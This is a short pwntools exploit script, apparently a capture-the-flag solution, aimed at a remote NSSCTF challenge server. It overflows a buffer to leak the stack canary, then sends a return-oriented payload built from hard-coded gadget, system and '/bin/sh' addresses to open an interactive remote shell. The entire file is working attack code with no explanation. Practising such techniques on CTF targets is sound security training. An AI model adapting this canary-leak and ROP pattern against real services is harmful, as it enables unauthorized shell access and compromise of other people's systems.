from pwn import *

context(os = 'linux', arch = 'amd64', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', 27608)
p.sendafter(b'Go Go Go!!!\n', b'a' * 0x29)

p.recvuntil(b'a' * 0x29)
canary = u64(p.recv(7).rjust(8, b'\x00'))
print(hex(canary))

pop_rdi_ = 0x4011de
ret_ = 0x40101a
_system = 0x401284
bin_sh_ = 0x404058
payload = flat(b'a' * (0x30 - 0x8), p64(canary), p64(ret_), p64(pop_rdi_), p64(bin_sh_), p64(_system))

p.send(payload)
p.interactive()